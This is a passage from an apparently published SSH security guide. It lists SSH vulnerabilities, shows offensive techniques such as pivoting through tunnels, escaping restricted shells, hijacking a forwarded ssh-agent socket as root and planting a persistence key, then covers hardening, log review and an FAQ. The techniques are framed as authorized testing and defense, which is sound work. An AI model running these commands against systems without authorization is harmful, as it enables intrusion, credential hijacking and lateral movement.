| CVE-2024-6387 (regreSSHion) | OpenSSH from 8.5p1 to 9.7p1, not on OpenBSD | Code execution as root without login; depends on timing and needs a lot of attempts |
| CVE-2024-3094 (xz) | xz 5.6.0 and 5.6.1, the release tarballs | A hidden backdoor inserted into the `liblzma` library |
| CVE-2025-32433 | Erlang/OTP's SSH server before `27.3.3`, `26.2.5.11` and `25.3.2.20` | Commands without credentials |
| CVE-2018-10933 | `libssh` before 0.7.6 and 0.8.4 | Access without authenticating |
| CVE-2023-48795 (Terrapin) | OpenSSH before 9.6 and others | A man in the middle removes messages at the start; low practical impact |
| CVE-2023-38408 | `ssh-agent` before 9.3p2 | Code on the computer of whoever forwards the agent to a hostile server |

`libssh` and Erlang aren't OpenSSH: you recognize them by the banner. In a real test, regreSSHion is flagged from the package version; trying it on a production server ties up connections and can lock out the administrators.

## SSH tunnels and port forwarding: reaching internal services

An SSH tunnel can carry other traffic: this is **port forwarding**. It's handy for admins; for attackers it's pivoting (using a compromised machine to reach others).

| Option | Where the port opens | When it's needed |
| --- | --- | --- |
| `-L` | On your computer | A specific service only the server can see |
| `-R` | On the server | Passing connections that reach the server on to your computer |
| `-D` | On your computer, as a SOCKS proxy | The whole internal network |
| `-J` | Nowhere | Going through a bridge server to reach another |

```bash
# Local: the web panel on port 8080 of the server opens on your PC
ssh -N -L 8080:localhost:8080 user@server

# Remote: port 9000 of the server reaches port 22 of your PC
ssh -N -R 9000:localhost:22 user@server

# Dynamic: SOCKS proxy on port 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Jump: through the first server to the second
ssh -J user@bastion user@internal
```

`-N` doesn't open a terminal, and `-f` sends everything to the background. With `-L`, `localhost` is seen by the server, not by you: it's the most common mistake. Through a SOCKS [proxy](/en/articles/proxy-server/) only complete TCP connections pass, so with Nmap you need `-sT` and `-Pn`, and the scan is slow. The port opened with `-R` answers only from the server itself, unless whoever runs it has turned on `GatewayPorts`.

There's also a real VPN with `-w`, but it needs `PermitTunnel` on the server, which is off by default.

### SSHFS: opening a remote folder as if it were yours

**SSHFS** mounts a server folder onto a folder on your computer, over SSH. You install nothing on the server: it only needs to accept SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# When you are done
fusermount3 -u ~/mnt
```

In an authorized test, it's handy for searching for passwords and keys with your PC's tools. If you're defending, remember that a user limited to SFTP can still read everything the permissions let them see.

### An “SFTP only” user can still open tunnels

Many servers give customers a user who can only transfer files, with `ForceCommand internal-sftp`. In our lab a normal command gets refused:

```text
This service allows sftp connections only.
```

Yet with the same user `ssh -N -L 9000:localhost:8080 user@server` opened the internal panel. `ForceCommand` blocks commands, not tunnels. When in a test you find credentials that seem “useless” because it's SFTP and nothing else, try this before discarding them.

### Breaking out of a restricted shell

Sometimes you get in and can only use a few commands, because the user has a restricted shell. Ask for another one at login:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

The second one avoids startup files, where the restriction often lives. It doesn't work if the limit is enforced by the server with `ForceCommand`.

## Hijacking the session: agent, added keys, and Kerberos

The SSH agent keeps already-unlocked keys in memory. With `ssh -A` an admin brings it along to the server, to jump to the next one. Whoever is root on that server can use it for as long as the session stays open, without ever seeing the key:

```bash
# As root on the compromised server
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` lists the loaded keys. The last line logs into another machine with the admin's identity. Newer versions may put the agent's file in `~/.ssh/agent`. If the admin uses `-J` instead of `-A`, there's nothing left to steal on the intermediate server.

To come back later, one extra line in `~/.ssh/authorized_keys` is enough: your public key. Changing the user's password doesn't remove it. In a test you do this only if the agreement allows it, you note it, and you remove it at the end.

On Windows networks with Linux machines joined to the domain, SSH can accept Kerberos (the ticket system of Active Directory). With a valid ticket the password isn't needed anymore:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

You need the machine's full name, not its IP address, and the clock synchronized with the domain controller.

## How to defend SSH: configuration, checks, and logs

The measure that matters most is turning off password login, which wipes out brute force, spraying, and factory credentials in one go. First check that you can log in with the key, and keep your current session open while you test. Then, in a file inside `/etc/ssh/sshd_config.d/`:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Replace `admin deploy` with your users: anyone not on the list stays out. If you use a second factor with a code, leave `KbdInteractiveAuthentication` on and require both with `AuthenticationMethods publickey,keyboard-interactive`.

> **The Ubuntu trap.** For most options, OpenSSH keeps the **first** value it reads, and the files in `sshd_config.d` are read before `sshd_config`. If `PasswordAuthentication yes` is set in there (on many cloud servers `50-cloud-init.conf` puts it there), your `no` in the main file doesn't count. That's how it went in our lab.

So don't trust the file: ask the server what it's actually using.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

If the second line replies `passwordauthentication yes`, look for the file that comes first.

### Closing tunnels and overly powerful keys

- **SFTP users**: add `DisableForwarding yes` next to `ForceCommand internal-sftp`, so tunnels disappear too.
- **Script keys**: in front of the key, in `authorized_keys`, write `restrict` and the allowed command, for example `command="/usr/local/bin/backup.sh",restrict`. Whoever steals it can only run that: in the lab, even the tunnel was refused.
- **Agent**: use `-J` instead of `-A` and put `AllowAgentForwarding no` where it isn't needed.
- **Tunnels for everyone else**: `AllowTcpForwarding no` helps little if the user has a shell, because they can bring their own program.

### What to look for in the logs

On Ubuntu the messages go to the system log:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Many `Failed password` followed by an `Accepted`** from the same address: it may be a successful brute force, or a user who mistyped. Check address, time, and count, and until you rule it out, treat the account as compromised.
- **`Accepted publickey` with a fingerprint you don't know**: compare it with `ssh-keygen -l -f` in the authorized keys. One extra is a door left open.
- **One address against many users**: that's spraying, and per-account lockouts won't stop it.

Fail2ban reads these messages and blocks anyone who keeps at it. It's useful on servers that must keep passwords or that run OpenSSH without PerSourcePenalties. Moving SSH to another port cuts down bot noise, but a full scan will find it again: treat it as housekeeping, not as a defense. Better to let only the VPN or known addresses reach port 22.

## SSH FAQ

### What is the default SSH port?

Port 22, over TCP. Port 2222 is the most common choice when moving it: you use `ssh -p 2222 user@server`. If a different port answers with `SSH-2.0`, it's SSH there too.

### What is a good SSH client on Windows?

The one already included: open PowerShell and type `ssh`. PuTTY and Bitvise are worth it if you prefer a graphical interface or want to save connections with one click. PuTTY uses its own key format, with the extension `.ppk`.

### How do I copy a file with SSH?

With `scp`: first the file, then the destination, as in `scp report.txt user@TARGET_IP:/tmp/`. For a folder add `-r`. SFTP does the same job interactively and uses the same port and credentials.

### Can I use SSH from my phone?

Yes, with an app that acts as a client. On Android there's Termux: install the `openssh` package and type `ssh user@server`, just like on a computer. On iPhone and iPad you need an app with an SSH client. The reverse, logging into an iPhone over SSH, isn't something Apple supports: it only works on jailbroken phones (iOS protections removed).

### Why do I get SSH “Permission denied (publickey)”?

The server only accepts keys, and none of yours works. Check the username, the key specified with `-i`, and the permissions on `authorized_keys`. With `ssh -v user@server` you see which keys the client is trying.

### Why do I get “Connection refused”?

The server is reachable, but nothing is answering on that port: SSH is off, it listens on another port, or a firewall rejects it. On the server, check with `sudo systemctl status ssh.service`, then retry with `-p` and the right port. If instead the command hangs and then times out, usually a firewall is dropping packets or the address is wrong.

### Is SSH safe if port 22 is exposed to the Internet?

The risk drops a lot if it only accepts keys, is up to date, and root can't log in, but an exposed service remains a target. If you can, let only a VPN reach it. With passwords enabled it will get automated login attempts nonstop, and a single weak account is enough to lose the server.

## Sources

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
